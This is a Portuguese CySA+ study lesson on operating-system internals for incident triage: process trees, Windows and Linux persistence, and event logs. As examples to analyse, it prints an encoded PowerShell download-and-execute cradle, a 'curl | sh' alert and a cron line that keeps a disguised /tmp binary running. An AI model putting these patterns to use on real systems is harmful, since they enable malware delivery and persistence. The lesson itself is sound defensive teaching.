---
id: cysa-l-1.1b
exam: cysa
lang: pt-br
title: 'Conceitos de sistemas operacionais para analistas: Windows, Linux, processos e persistência'
summary: 'Os componentes internos dos sistemas operacionais que o analista consulta na triagem: processos, serviços, registro, logs, tarefas agendadas, permissões de arquivos e locais onde o malware pode se ocultar.'
---

## Cenário

Um alerta de EDR informa que `winword.exe` iniciou `powershell.exe` com um comando codificado em uma estação de trabalho de vendas. O usuário já encerrou o expediente. Você tem acesso remoto somente para leitura ao host. Antes de decidir se é um dropper baseado em macro ou um script administrativo, precisa interpretar o sistema operacional como um invasor faria: qual processo iniciou outro, o que foi deixado para sobreviver à reinicialização e quais logs registram a atividade. Analistas que conhecem apenas o texto do alerta ficam parados. Quem entende o sistema operacional consegue avançar.

## O que você precisa saber

### Processos e árvore de processos pai e filho

Cada programa em execução é um processo com um identificador de processo (PID), um identificador do processo pai (PPID), um contexto de usuário e um caminho em disco. Softwares legítimos seguem cadeias previsíveis. `explorer.exe` inicia aplicações do usuário. `services.exe` inicia serviços. Em atividades normais, `winword.exe` raramente inicia `cmd.exe` ou `powershell.exe`. Isso é comum em documentos maliciosos.

Para qualquer processo, faça estas perguntas:

- Qual é o processo pai? Essa relação é normal para o processo filho?
- O caminho da imagem está no local esperado? `C:\Windows\System32\svchost.exe` é esperado. `C:\Users\Public\svchost.exe` pode ser uma imitação.
- O binário está assinado? Por quem?
- Qual linha de comando foi usada? Strings longas em Base64 depois de `-enc` ou `-EncodedCommand` ocultam o comando real.
- Quais conexões de rede e processos filhos foram criados?

No Linux, os mesmos dados ficam em `/proc/<pid>/`: `exe` (link para o binário), `cmdline`, `cwd`, `environ` e `fd/` para arquivos e sockets abertos. Se `exe` mostra `(deleted)`, o processo foi iniciado a partir de um arquivo removido depois da execução, um truque clássico sem arquivo.

### Componentes internos do Windows que vale conhecer

- **Registro.** Banco de dados hierárquico de configurações. Chaves Run como `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` e `HKLM\...\Run` iniciam programas no logon. Serviços ficam em `HKLM\SYSTEM\CurrentControlSet\Services`.
- **Serviços.** Processos em segundo plano gerenciados pelo Service Control Manager. Um serviço novo instalado em um caminho gravável pelo usuário é suspeito (evento 7045 no log System).
- **Tarefas agendadas.** Persistência e execução por meio de `schtasks` ou da biblioteca Task Scheduler (evento 4698 na criação da tarefa, se a auditoria estiver habilitada).
- **Assinaturas de eventos WMI.** Persistência sem arquivo que aciona código diante de um evento.
- **Windows Event Log.** `Security` (logon 4624, falha de logon 4625, criação de processo 4688, conta criada 4720, membro adicionado a grupo local 4732), `System` (instalação de serviços), `Microsoft-Windows-PowerShell/Operational` (registro de blocos de script, evento 4104) e, se Sysmon estiver instalado, `Microsoft-Windows-Sysmon/Operational`.
- **Tokens de acesso e privilégios.** Um processo é executado com o token do usuário. Ferramentas como `whoami /priv` mostram privilégios como `SeDebugPrivilege`, que invasores usam para ler a memória de outros processos.

### Componentes internos do Linux que vale conhecer

- **Contas e autenticação.** `/etc/passwd`, `/etc/shadow` (hashes, somente root), `/etc/sudoers` e `/etc/sudoers.d/`. Eventos de autenticação ficam em `/var/log/auth.log` (família Debian), `/var/log/secure` (família Red Hat) ou no journal (`journalctl -u ssh`).
- **Locais de persistência.** `cron` (`/etc/crontab`, `/etc/cron.*`, `crontab -l`), arquivos de unidade systemd (`/etc/systemd/system/`), `~/.ssh/authorized_keys`, arquivos de perfil do shell (`~/.bashrc`, `/etc/profile.d/`) e entradas `LD_PRELOAD`.
- **Permissões.** Bits `rwx` para proprietário, grupo e outros. Binários SUID são executados com os privilégios do proprietário. Por isso, um arquivo SUID inesperado pode indicar escalonamento de privilégios: `find / -perm -4000 -type f 2>/dev/null`.
- **Logs.** `/var/log/syslog` ou `messages`, `/var/log/audit/audit.log` quando auditd está em execução e logs de servidor web em `/var/log/nginx` ou `/var/log/apache2`.

### Mecanismos comuns de persistência

| Mecanismo | Windows | Linux |
| --- | --- | --- |
| Início no logon | Chaves Run e RunOnce, pasta Startup | `~/.bashrc`, arquivos de inicialização automática da área de trabalho |
| Início na inicialização | Serviços, drivers | Unidades systemd, scripts init |
| Execução agendada | Tarefas agendadas | cron, timers systemd |
| Acesso remoto | Novo administrador local, RDP habilitado | Nova chave SSH em `authorized_keys` |
| Ocultação | Assinaturas WMI, sequestro da ordem de busca de DLL | `LD_PRELOAD`, binários modificados |

O MITRE ATT&CK agrupa esses métodos na tática Persistência (TA0003). Esse índice ajuda a encontrar o nome de uma técnica para um relatório.

## Como funciona na prática

Retome o alerta. Comece pelo processo e expanda a análise.

**1. Registre a cadeia.** O EDR mostra que `winword.exe` (PID 4120) iniciou `powershell.exe` (PID 7788) com:

```text
powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA...
```

**2. Decodifique o comando.** No PowerShell, Base64 usa UTF-16LE. Faça a análise em uma estação própria, nunca no computador infectado:

```text
$ echo 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA' | base64 -d | iconv -f UTF-16LE -t UTF-8
IEX (New-Object
```

A decodificação completa revela `IEX (New-Object Net.WebClient).DownloadString('http://...')`: baixar e executar. Esse comportamento de download cradle é um forte indicador malicioso. A técnica ATT&CK é T1059.001, PowerShell.

**3. Verifique o registro de blocos de script.** Se estiver habilitado, o evento 4104 no log PowerShell Operational contém o script desofuscado, mesmo quando a linha de comando foi codificada.

```text
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} -MaxEvents 20 |
  Select-Object TimeCreated, @{n='Script';e={$_.Message.Substring(0,[Math]::Min(300,$_.Message.Length))}}
```

**4. Procure persistência.** Consulte os locais habituais em busca de entradas criadas perto do horário do alerta.

```text
reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run Author"
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} -MaxEvents 10
```

**5. Defina o escopo.** No SIEM, pesquise o mesmo URL de download, o mesmo hash de arquivo ou outros hosts que tiveram `winword.exe` iniciando um shell nos últimos 30 dias.

**Variante Linux.** Um alerta mostra um `curl | sh` desconhecido executado por uma conta de servidor web. Você verifica:

```text
$ ps -eo pid,ppid,user,etime,cmd --sort=start_time | tail -n 15
$ ls -l /proc/2291/exe /proc/2291/cwd
lrwxrwxrwx 1 www-data www-data 0 Nov 23 02:14 /proc/2291/exe -> /tmp/.x/kworker (deleted)
$ crontab -u www-data -l
*/5 * * * * /tmp/.x/kworker >/dev/null 2>&1
```

Um binário com nome de thread do kernel, executado em `/tmp`, removido depois da inicialização e reiniciado pelo cron: persistência e evasão de defesa em quatro linhas.

## Comparação das plataformas na triagem

| Pergunta | Windows | Linux |
| --- | --- | --- |
| Quem fez login? | Security 4624, 4625 | `auth.log`, `secure`, `last`, `lastb` |
| O que foi iniciado? | Security 4688, Sysmon 1 | auditd `execve`, `ps`, `/proc` |
| O que inicia na inicialização? | Serviços, chaves Run, tarefas | systemd, cron, scripts rc |
| Quem tem privilégios de administrador? | Grupo Local Administrators | Grupo `sudo`, `sudoers`, UID 0 |
| O que está escutando? | `netstat -ano`, `Get-NetTCPConnection` | `ss -tulpn` |

## Erros comuns

- **Julgar apenas pelo nome.** Malware copia nomes legítimos. Verifique caminho, assinatura, processo pai e hash.
- **Executar ferramentas no host suspeito que alteram evidências.** Prefira coleta somente para leitura e capture primeiro os dados voláteis, como processos e conexões, antes de reiniciar ou limpar.
- **Parar na primeira entrada de persistência.** Invasores deixam várias. Remova uma e o host pode voltar na próxima reinicialização.
- **Esquecer que o registro de logs é opcional.** Se as linhas de comando 4688 ou o registro de blocos de script estiverem desabilitados, informe isso no relatório e recomende habilitá-los.
- **Tratar ferramentas administrativas como prova de ataque.** Administradores também usam PowerShell, `psexec` e `wmic`. O contexto e a sequência determinam o significado.

## Foco do exame

- Identifique relações anormais entre processos pai e filho e caminhos inesperados de imagem.
- Saiba onde a persistência fica no Windows e no Linux e quais logs mostram sua criação.
- Escolha o log ou comando correto para responder a uma pergunta de triagem em determinado sistema operacional.
- Explique por que o registro de linhas de comando e scripts é importante nas investigações.
- Entenda como permissões de arquivo, SUID e arquivos de contas podem indicar escalonamento de privilégios.

## Resumo

- A triagem começa pela árvore de processos: pai, filho, caminho, assinatura e linha de comando.
- No Windows, a persistência pode usar chaves Run, serviços, tarefas agendadas e WMI. No Linux, pode usar cron, systemd, chaves SSH e perfis do shell.
- PowerShell codificado e download cradles são padrões comuns de execução (T1059.001).
- Leia os logs disponíveis e registre quais nunca foram habilitados.
- Procure vários mecanismos de persistência e pesquise o mesmo indicador em toda a frota.
